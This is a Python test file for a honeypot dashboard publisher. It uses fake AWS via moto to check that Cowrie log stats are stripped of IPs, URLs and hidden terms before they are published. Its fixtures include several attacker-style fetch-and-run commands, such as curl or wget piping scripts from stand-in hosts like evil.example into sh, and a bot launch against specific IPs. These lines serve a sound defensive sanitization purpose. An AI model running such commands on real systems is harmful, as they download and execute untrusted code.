"""Tests for the dashboard publisher in pipeline/publish.py (fake AWS via moto)."""
import datetime
import json
import re

import boto3
import pytest
from moto import mock_aws

import handler
import publish

NOW = datetime.datetime(2026, 12, 22, 18, 5, tzinfo=datetime.timezone.utc)
SITE = "honeypot-site-test"
FULL_IPV4 = re.compile(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b")


# --- cleaning text values -------------------------------------------------------

@pytest.mark.parametrize("raw, clean", [
    ("wget http://evil.example/bot.sh -O x", "wget <url> -O x"),
    ("curl -s HTTPS://a.b/c|sh", "curl -s <url>"),
    ("tftp://10.0.0.1/x", "<url>"),
    ("wget evil.example/bot.sh", "wget <url>"),
    ("./sshd 45.9.1.2", "./sshd 45.9.x.x"),
    ("cat /proc/cpuinfo", "cat /proc/cpuinfo"),
    ("cd /tmp; ./a.sh", "cd /tmp; ./a.sh"),
    ("echo \x1b[31mred", "echo [31mred"),
    ("#!/bin/bash\necho  hi", "#!/bin/bash echo hi"),
    ("  uname -a  ", "uname -a"),
])
def test_scrub(raw, clean):
    assert publish.scrub(raw, 60) == clean


def test_scrub_cuts_long_values():
    assert publish.scrub("x" * 100, 40) == "x" * 40


def test_top_keeps_frequent_values_only():
    counts = {"admin": 5, "123456": 5, "root": 9, "once": 1}
    assert publish.top(counts, 10, 2, 40) == [["root", 9], ["123456", 5], ["admin", 5]]


def test_top_merges_values_that_differ_only_by_url():
    counts = {"wget http://a.example/x": 2, "wget http://b.example/y": 2}
    assert publish.top(counts, 10, 3, 60) == [["wget <url>", 4]]


def test_top_drops_hidden_values():
    counts = {"Acme2026!": 33, "123456": 16}
    assert publish.top(counts, 10, 2, 40, hidden={"acme"}) == [["123456", 16]]


def test_hidden_terms_are_left_out_of_both_periods():
    c = counters(password__Acme2026x=33, password__123456=16,
                 username__acme=5, username__root=9)
    c["command#grep -ril acme /etc"] = 4
    c["command#uname -a"] = 4
    stats = publish.build_stats(c, {"2026-12-22": c}, NOW, hidden={"acme"})
    for period in ("all_time", "last_30_days"):
        assert stats[period]["passwords"] == [["123456", 16]]
        assert stats[period]["usernames"] == [["root", 9]]
        assert stats[period]["commands"] == [["uname -a", 4]]
    assert "acme" not in json.dumps(stats).lower()


def test_top_limits_the_list():
    counts = {f"p{i}": 10 + i for i in range(20)}
    assert len(publish.top(counts, 10, 1, 40)) == 10


# --- building stats.json --------------------------------------------------------

def counters(**kw):
    """counters(connections=3, country__France=2) -> {"connections": 3, "country#France": 2}"""
    return {k.replace("__", "#"): v for k, v in kw.items()}


def test_summarize_totals_and_lists():
    c = {"connections": 10, "unique_ips": 7, "login_attempts": 4, "logins_accepted": 1,
         "country#France": 6, "country#Unknown": 4, "hour#03": 2, "hour#23": 8,
         "password#123456": 3, "username#root": 4,
         "attack_type#reconnaissance": 2, "attack_type#other": 0}
    s = publish.summarize(c)
    assert s["totals"]["connections"] == 10
    assert s["totals"]["unique_ips"] == 7
    assert s["totals"]["countries"] == 1           # "Unknown" isn't a country
    assert s["totals"]["file_uploads"] == 0        # missing counters are 0
    assert s["per_hour"][3] == 2 and s["per_hour"][23] == 8 and len(s["per_hour"]) == 24
    assert s["countries"] == [["France", 6]]
    assert s["passwords"] == [["123456", 3]]
    assert s["attack_types"] == {"reconnaissance": 2}  # corrected-away labels drop out


def test_per_day_fills_quiet_days_up_to_today():
    days = {"2026-12-19": counters(connections=5), "2026-12-21": counters(connections=2)}
    stats = publish.build_stats({}, days, NOW)
    assert stats["per_day"] == [["2026-12-19", 5], ["2026-12-20", 0],
                                ["2026-12-21", 2], ["2026-12-22", 0]]
    assert stats["first_day"] == "2026-12-19"
    assert stats["updated"] == "2026-12-22T18:05:00Z"


def test_last_30_days_window():
    days = {"2026-11-22": counters(connections=100, password__old=5),  # 31 days ago
            "2026-11-23": counters(connections=1, password__new=5),    # 30th day back
            "2026-12-22": counters(connections=2)}
    recent = publish.build_stats({}, days, NOW)["last_30_days"]
    assert recent["totals"]["connections"] == 3
    assert recent["passwords"] == [["new", 5]]
    assert recent["totals"]["unique_ips"] is None  # can't be added up over days


def test_no_data_yet():
    stats = publish.build_stats({}, {}, NOW)
    assert stats["per_day"] == [["2026-12-22", 0]]
    assert stats["all_time"]["totals"]["connections"] == 0


# --- with fake AWS --------------------------------------------------------------

@pytest.fixture
def aws(monkeypatch):
    for name, value in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing",
                        "AWS_SESSION_TOKEN": "testing", "AWS_DEFAULT_REGION": "eu-west-3"}.items():
        monkeypatch.setenv(name, value)
    with mock_aws():
        s3 = boto3.client("s3")
        s3.create_bucket(Bucket=SITE,
                         CreateBucketConfiguration={"LocationConstraint": "eu-west-3"})
        table = boto3.resource("dynamodb").create_table(
            TableName="stats",
            KeySchema=[{"AttributeName": "pk", "KeyType": "HASH"},
                       {"AttributeName": "sk", "KeyType": "RANGE"}],
            AttributeDefinitions=[{"AttributeName": "pk", "AttributeType": "S"},
                                  {"AttributeName": "sk", "AttributeType": "S"}],
            BillingMode="PAY_PER_REQUEST")
        yield s3, table


def attack_events():
    """Two days of traffic with IPs and URLs in every field that can hold text."""
    out = []
    for i in range(4):
        ip = f"185.220.101.{i}"
        s = f"s{i}"
        day = "2026-12-21" if i < 2 else "2026-12-22"
        out += [
            {"eventid": "cowrie.session.connect", "session": s, "src_ip": ip,
             "timestamp": f"{day}T10:00:0{i}Z"},
            {"eventid": "cowrie.login.success", "session": s, "src_ip": ip,
             "username": "root", "password": "10.0.0.1", "timestamp": f"{day}T10:00:1{i}Z"},
            {"eventid": "cowrie.command.input", "session": s, "src_ip": ip,
             "input": "wget http://45.9.1.2/bot.sh", "timestamp": f"{day}T10:00:2{i}Z"},
            {"eventid": "cowrie.command.input", "session": s, "src_ip": ip,
             "input": "nohup ./sshd 45.9.1.2 45.9.1.3 &", "timestamp": f"{day}T10:00:3{i}Z"},
            {"eventid": "cowrie.command.input", "session": s, "src_ip": ip,
             "input": "curl evil.example/x.sh|sh", "timestamp": f"{day}T10:00:4{i}Z"},
            {"eventid": "cowrie.session.closed", "session": s, "src_ip": ip,
             "timestamp": f"{day}T10:00:5{i}Z"},
        ]
    return out


COUNTRY = {"185.220.101.0": "Germany", "185.220.101.1": "Germany",
           "185.220.101.2": "France", "185.220.101.3": "Unknown"}.get


def count_with_lambda(table, events):
    handler.process_lines([json.dumps(e) for e in events], table, country=COUNTRY,
                          exclude_ips=set(), salt="s", now=0)


def test_published_json_never_contains_ips_or_urls(aws):
    s3, table = aws
    count_with_lambda(table, attack_events())
    publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)

    text = s3.get_object(Bucket=SITE, Key="stats.json")["Body"].read().decode()
    assert not FULL_IPV4.findall(text)
    assert "://" not in text
    assert "evil.example" not in text
    stats = json.loads(text)
    assert ["wget <url>", 4] in stats["all_time"]["commands"]
    assert ["nohup ./sshd 45.9.x.x 45.9.x.x &", 4] in stats["all_time"]["commands"]
    # the latest-activity list is checked too, and never carries passwords
    assert len(stats["latest"]) == 4
    assert "nohup ./sshd 45.9.x.x 45.9.x.x &" in stats["latest"][0]["commands"]
    assert all("password" not in e and "passwords" not in e for e in stats["latest"])


def test_publish_writes_stats_json_for_the_browser(aws):
    s3, table = aws
    count_with_lambda(table, attack_events())
    stats = publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)

    obj = s3.get_object(Bucket=SITE, Key="stats.json")
    assert obj["ContentType"] == "application/json"
    assert "max-age=60" in obj["CacheControl"]
    assert json.loads(obj["Body"].read()) == stats

    t = stats["all_time"]["totals"]
    assert (t["connections"], t["unique_ips"], t["countries"]) == (4, 4, 2)
    assert t["command_sessions"] == 4
    assert stats["all_time"]["attack_types"] == {"malware download": 4}
    # starts at the first day with data, not at FIRST_DAY (only how far back it reads)
    assert stats["per_day"] == [["2026-12-21", 2], ["2026-12-22", 2]]


def test_publish_only_reads_counters_and_the_recent_list(aws, monkeypatch):
    s3, table = aws
    count_with_lambda(table, attack_events())  # also writes IP#, SESSION# items
    asked = []
    real_query = table.query

    def spy(**kwargs):
        asked.append(kwargs["KeyConditionExpression"].get_expression()["values"][1])
        return real_query(**kwargs)
    monkeypatch.setattr(table, "query", spy)
    monkeypatch.setattr(table, "scan", lambda **kw: pytest.fail("must not scan the table"))

    publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)
    assert all(pk in ("TOTAL", "RECENT") or pk.startswith("DAY#") for pk in asked)
    assert "RECENT" in asked


def test_reads_every_page_of_a_big_partition(aws):
    _, table = aws
    with table.batch_writer() as batch:
        for i in range(3000):
            batch.put_item(Item={"pk": "TOTAL", "sk": f"password#p{i:04d}-" + "x" * 300, "n": 1})
    assert len(publish.read_partition(table, "TOTAL")) == 3000


def test_local_preview_matches_the_lambdas(aws):
    # the preview (python pipeline/publish.py --local) must show the same
    # numbers as the real pipeline, so it can be trusted while designing
    s3, table = aws
    events = attack_events()
    count_with_lambda(table, events)
    from_lambda = publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)

    total, days = publish.counters_from_events(events, COUNTRY)
    recent = publish.recent_from_events(events, COUNTRY)
    assert publish.build_stats(total, days, NOW, recent_sessions=recent) == from_lambda
    assert len(from_lambda["latest"]) == 4


def test_lambda_handler(aws, monkeypatch):
    s3, table = aws
    count_with_lambda(table, attack_events())
    monkeypatch.setenv("TABLE_NAME", "stats")
    monkeypatch.setenv("SITE_BUCKET", SITE)
    monkeypatch.setenv("FIRST_DAY", "2026-12-20")
    assert publish.lambda_handler({}, None)["connections"] == 4
    assert s3.get_object(Bucket=SITE, Key="stats.json")


def test_lambda_handler_uses_hidden_terms_setting(aws, monkeypatch):
    s3, table = aws
    count_with_lambda(table, attack_events())   # every login used username "root"
    monkeypatch.setenv("TABLE_NAME", "stats")
    monkeypatch.setenv("SITE_BUCKET", SITE)
    monkeypatch.setenv("FIRST_DAY", "2026-12-20")
    monkeypatch.setenv("HIDDEN_TERMS", "ROOT")
    publish.lambda_handler({}, None)
    stats = json.loads(s3.get_object(Bucket=SITE, Key="stats.json")["Body"].read())
    assert stats["all_time"]["usernames"] == []
    assert stats["all_time"]["totals"]["login_attempts"] == 4  # counts are kept


# --- latest activity ----------------------------------------------------------------

def test_latest_entry_is_cleaned_before_publishing():
    from decimal import Decimal  # what DynamoDB returns for numbers
    entry = {"closed_at": "2026-12-22T10:01:00Z", "time": "2026-12-22T10:00:00Z",
             "country": "France", "usernames": ["root", "acme-admin"],
             "logins": Decimal(2), "login_ok": True, "attack_type": "malware download",
             "n_commands": Decimal(12),
             "commands": ["wget http://45.9.1.2/bot.sh", "grep -r acme /etc"]
                         + [f"echo {i}" for i in range(10)],
             "files": ["bot.sh", "acme.tgz"]}
    out = publish.latest_entry(entry, hidden={"acme"})
    assert out == {
        "time": "2026-12-22T10:00:00Z", "country": "France",
        "usernames": ["root", "[hidden]"], "logins": 2, "login_ok": True,
        "attack_type": "malware download", "n_commands": 12,
        "commands": ["wget <url>", "[hidden]"] + [f"echo {i}" for i in range(8)],
        "files": ["bot.sh", "[hidden]"],
    }
    json.dumps(out)  # plain JSON types only


def test_latest_list_is_newest_first_and_short(aws):
    s3, table = aws
    events = []
    for i in range(12):
        ip, sid, ts = f"185.220.101.{i}", f"s{i:02d}", f"2026-12-22T10:{i:02d}:"
        events += [
            {"eventid": "cowrie.session.connect", "session": sid, "src_ip": ip, "timestamp": ts + "00Z"},
            {"eventid": "cowrie.command.input", "session": sid, "src_ip": ip,
             "input": f"echo {i}", "timestamp": ts + "10Z"},
            {"eventid": "cowrie.session.closed", "session": sid, "src_ip": ip, "timestamp": ts + "20Z"},
        ]
    count_with_lambda(table, events)
    stats = publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)
    assert [e["commands"] for e in stats["latest"]] == [[f"echo {i}"] for i in range(11, 1, -1)]


def test_no_sessions_yet_gives_an_empty_list(aws):
    s3, table = aws
    assert publish.publish(table, s3, SITE, first_day="2026-12-20", now=NOW)["latest"] == []
